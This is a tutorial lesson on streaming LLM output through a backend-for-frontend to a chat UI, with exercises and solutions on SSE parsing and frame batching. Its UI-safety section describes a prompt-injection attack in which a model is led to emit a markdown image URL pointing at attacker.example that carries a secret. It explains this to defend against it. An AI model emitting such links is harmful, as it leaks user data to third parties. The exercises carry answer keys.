---
title: Streaming LLM responses and front-end design for chat UIs
description: Getting tokens from the model to the screen - SSE vs WebSocket vs fetch streams, proxies and BFFs that do not buffer, cancellation that stops spend, resumable generations, and the chat UI concerns of rendering, scrolling, accessibility and safe markdown.
minutes: 20
objectives:
  - Stream model output through a BFF to the browser without buffering, and cancel it end to end
  - Parse a token stream robustly across arbitrary network chunk boundaries
  - Design a chat UI that renders incrementally, stays responsive and accessible, and renders model output safely
---

## Explain it like I'm 10

Streaming means showing an AI's answer word by word as it is produced, instead of making the user wait for the whole thing. This lesson covers how the words travel from the model to the screen without getting stuck, and how to design a chat interface that stays smooth and safe.

Think of a relay of kids passing notes down a line from the kitchen to your table. If any kid in the line waits to collect the whole stack before passing it on, the stream stops being a stream. On your table, instead of rewriting the page for every single word, you add new words in small batches each moment, so your hand does not get tired.

Tiny example: an answer of 600 tokens at 50 tokens per second takes 12 seconds to finish, but the first words can appear in under one second. If 100 tokens arrive each second, updating the screen about 60 times a second instead of 100 keeps it smooth.

Words to know:
- **Streaming response**: sending output in pieces as it is produced.
- **SSE**: server-sent events, a simple one-way stream over HTTP.
- **Buffering**: a hop holding data until it has a lot, which breaks streaming.
- **BFF**: a small server between the browser and the model provider.
- **AbortController**: the browser tool that cancels a request, used by a Stop button.
- **Animation frame**: one screen repaint, about every 16 milliseconds.
- **Virtualised list**: drawing only the messages that are on screen.
- **Sanitiser**: code that strips dangerous HTML from model output before showing it.

## Why stream

A 600-token answer at 50 tokens/s takes 12 s to finish but can start appearing in under a second (lesson 02). Streaming turns a 12 s wait into reading at the speed of generation, which is why every chat product does it. The design work is making the stream survive every hop between the model and the pixels.

## The path of a token

```text
model provider --(SSE over HTTPS)--> LLM gateway --(stream)--> BFF (Next.js route handler / Node)
   --(SSE or fetch ReadableStream)--> browser: parser -> state store -> renderer (markdown, code) -> screen
persist: BFF/gateway appends the message to the conversation store as it streams (or at the end)
```

| Transport to the browser | Fits | Notes |
|---|---|---|
| SSE (`text/event-stream`) | one-way token streams | built-in reconnect and `Last-Event-ID` with `EventSource`, but `EventSource` only does GET without a body, so chat apps usually `fetch` POST and parse SSE from `response.body` |
| `fetch` + `ReadableStream` (NDJSON or SSE framing) | POST with a JSON body, auth headers | you write the parser and reconnect logic |
| WebSocket | bidirectional, voice, collaborative sessions | own framing, harder through some proxies, sticky connections |

Provider APIs themselves stream with SSE: events carrying text deltas, then a final event with usage and a stop reason.

## Every hop must not buffer

Streams usually break not in code but in infrastructure that buffers until the response is complete:

- Reverse proxies: NGINX buffers proxied responses by default (`proxy_buffering off;` or the `X-Accel-Buffering: no` response header for that route).
- Compression middleware that waits for a full block; serverless platforms or CDNs that do not support streaming responses on the route.
- Idle timeouts on load balancers (send a comment line `: ping` every ~15 s during long tool calls).
- In Next.js App Router, return a `Response` whose body is a `ReadableStream` from a route handler; do not `await` the full upstream body first.

```ts
// app/api/chat/route.ts (sketch): proxy the gateway stream without buffering, forward cancellation
export async function POST(req: Request) {
  const { messages } = await req.json();
  const upstream = await fetch(process.env.GATEWAY_URL + "/v1/chat", {
    method: "POST",
    headers: { "content-type": "application/json", authorization: `Bearer ${await serviceToken()}` },
    body: JSON.stringify({ messages, stream: true }),
    signal: req.signal,                          // browser disconnect / Stop -> abort upstream -> stop paying for tokens
  });
  return new Response(upstream.body, {
    headers: { "content-type": "text/event-stream", "cache-control": "no-cache, no-transform", "x-accel-buffering": "no" },
  });
}
```

## Cancellation and resumption

- The **Stop** button calls `AbortController.abort()`; the BFF sees the request signal abort and aborts its upstream request; the gateway closes the provider stream. Generation (and billing) stops. Without propagation, the model keeps generating tokens nobody sees.
- **Disconnects** (mobile network change, laptop sleep): either let the generation continue server-side, persisting chunks with an index, and let the client resume by `messageId` and last received offset; or mark it interrupted and offer "regenerate". Resumable streams cost storage and complexity; decide per product.
- **Retries** must not double-bill or duplicate messages: the client sends a message id (idempotency key) with each user turn.

```js run
// Consume an async token stream and cancel after a budget, as a Stop button would.
// The producer checks the abort signal before each token, so cancellation stops generation, not just display.
async function* generate(tokens, signal) {
  for (const t of tokens) {
    if (signal.aborted) return;          // upstream stops producing (and billing)
    await Promise.resolve();             // yield to the event loop like a real network read
    yield t;
  }
}
const controller = new AbortController();
let consumed = 0, shown = "";
const tokens = ["The", " cache", " is", " stale", " because", " the", " TTL", " is", " too", " long", "."];
for await (const t of generate(tokens, controller.signal)) {
  shown += t; consumed++;
  if (consumed === 4) controller.abort();   // user pressed Stop after the 4th token
}
console.log(JSON.stringify(shown));
console.log("tokens generated:", consumed, "of", tokens.length);
```

## Front-end design for chat UIs (RADIO)

**Requirements.** Streamed answers, stop and regenerate, conversation history, edit and resend, citations, code blocks with copy, attachments, feedback (thumbs), mobile and keyboard friendly, accessible, INP < 200 ms even while streaming.

**Architecture and data model.**

```text
conversation store: { conversations: byId, messages: byId { id, role, parts: [text | toolCall | citation], status: streaming|done|error|stopped } }
server state: conversation list and history via a server-state cache (paginated, cursor)
streaming state: the in-progress assistant message is local state appended per frame, persisted on completion
```

**Rendering and performance.**

- Append tokens to a buffer and render **at most once per animation frame** (or every 30-50 ms), not once per token; at 100 tokens/s naive per-token React updates and markdown re-parses make the page janky.
- Incremental markdown: re-parse only the last block; close unbalanced code fences for display so a half-streamed code block does not swallow the page.
- Long conversations: virtualise the message list; keep finished messages memoised.
- Syntax highlighting after the code block completes (or in a worker).

**Scrolling.** Auto-scroll while the user is at the bottom; stop auto-scrolling the moment they scroll up to read; show a "jump to latest" button. Reserve space to avoid layout shift (CLS) when citations or images arrive.

**Accessibility.** Messages in a log region (`role="log"`); announce the **completed** answer (or throttled sentences) via a polite live region rather than every token; the Stop button is reachable by keyboard and labelled; focus returns to the input after sending.

**Safety in the UI.** Model output is untrusted input: render markdown with a sanitiser and no raw HTML; links get `rel="noopener noreferrer"` and show their real destination; **block or proxy markdown images**, because an injected instruction can make the model emit `![x](https://attacker.example/?q=<secret>)` and the browser would leak data simply by loading it. Never execute generated code in the page.

**States.** Waiting for first token (skeleton or "thinking" indicator after ~300 ms), streaming, tool use in progress ("Searching documents..."), done, stopped, error with retry, rate limited (show when to retry).

## Exercise: parse SSE across chunk boundaries

Network chunks split events anywhere, even inside a line. Implement `feed(chunk)` that buffers text, extracts complete events (separated by a blank line), handles `data:` lines only for events without an `event:` field (others, like `ping`, are ignored), appends `JSON.parse(data).d` to `text`, and sets `done` on `data: [DONE]`. Print the text, the number of text deltas and `done`.

```js exercise id=sd-sse-parse
let buffer = "", text = "", deltas = 0, done = false;
function feed(chunk) {
  // TODO append to buffer, split complete events on "\n\n", keep the remainder
}
for (const chunk of [
  'data: {"d":"Hel"}\n\ndata: {"d":"lo"',
  '}\n\nevent: ping\ndata: {}\n\nda',
  'ta: {"d":", world"}\n\ndata: [DONE]\n\n',
]) feed(chunk);
console.log(JSON.stringify(text), "deltas", deltas, "done", done);
```

```text expect id=sd-sse-parse
"Hello, world" deltas 3 done true
```

```js solution id=sd-sse-parse
let buffer = "", text = "", deltas = 0, done = false;
function feed(chunk) {
  buffer += chunk;
  let idx;
  while ((idx = buffer.indexOf("\n\n")) >= 0) {
    const raw = buffer.slice(0, idx);
    buffer = buffer.slice(idx + 2);
    const lines = raw.split("\n");
    if (lines.some(l => l.startsWith("event:"))) continue;
    const data = lines.filter(l => l.startsWith("data:")).map(l => l.slice(5).trim()).join("\n");
    if (data === "[DONE]") { done = true; continue; }
    if (data) { text += JSON.parse(data).d; deltas++; }
  }
}
for (const chunk of [
  'data: {"d":"Hel"}\n\ndata: {"d":"lo"',
  '}\n\nevent: ping\ndata: {}\n\nda',
  'ta: {"d":", world"}\n\ndata: [DONE]\n\n',
]) feed(chunk);
console.log(JSON.stringify(text), "deltas", deltas, "done", done);
```

> A parser that does `JSON.parse` on each network chunk works in local testing (where chunks happen to align with events) and fails in production behind proxies that re-chunk. Always buffer to event boundaries.

## Exercise: batch renders per animation frame

Tokens arrive at the given millisecond timestamps. Rendering once per token is wasteful; instead flush the buffer once per 16 ms frame (frame `k` covers `[16k, 16k + 16)`). Print the number of renders with per-token rendering and with per-frame batching, and the frames that render.

```js exercise id=sd-render-batch
const arrivals = [0, 3, 5, 17, 20, 40, 41, 42, 90];
const FRAME = 16;
// TODO
console.log("per-token renders", 0);
console.log("per-frame renders", 0, "frames", []);
```

```text expect id=sd-render-batch
per-token renders 9
per-frame renders 4 frames [
  0,
  1,
  2,
  5
]
```

```js solution id=sd-render-batch
const arrivals = [0, 3, 5, 17, 20, 40, 41, 42, 90];
const FRAME = 16;
const frames = [...new Set(arrivals.map(t => Math.floor(t / FRAME)))];
console.log("per-token renders", arrivals.length);
console.log("per-frame renders", frames.length, "frames", frames);
```

## Interview check

**Q: SSE, WebSocket or fetch streaming for an LLM chat?**
> The model output is one-way, so SSE framing fits; because chat requests are POSTs with a JSON body and auth, most apps use `fetch` and parse SSE from the response body rather than `EventSource`. WebSockets make sense for bidirectional sessions such as voice or collaborative agents.

**Q: Streaming works locally but arrives all at once in production. Why?**
> Something buffers: a reverse proxy (NGINX `proxy_buffering`), compression middleware, a CDN or serverless platform without streaming on that route, or the BFF awaiting the full upstream body. Disable buffering per route, set `cache-control: no-transform`, and pipe the upstream stream through.

**Q: What should the Stop button do on the server?**
> Abort the request end to end: the browser aborts its fetch, the BFF observes the request signal and aborts the gateway call, and the gateway closes the provider stream so generation and billing stop. Mark the message as stopped and persist the partial text.

**Q: How do you keep the UI responsive while 100 tokens per second arrive?**
> Buffer tokens and render at most once per animation frame, re-parse only the last markdown block, memoise finished messages, virtualise long histories, highlight code after blocks close or in a worker, and do not announce every token to screen readers.

**Q: Why is rendering model output a security concern?**
> The output can be steered by prompt injection from retrieved documents or user content. Raw HTML enables XSS, and markdown images or links can exfiltrate data through URLs the browser fetches automatically. Sanitise, disallow raw HTML, proxy or block external images, show link targets, and never execute generated code in the page.
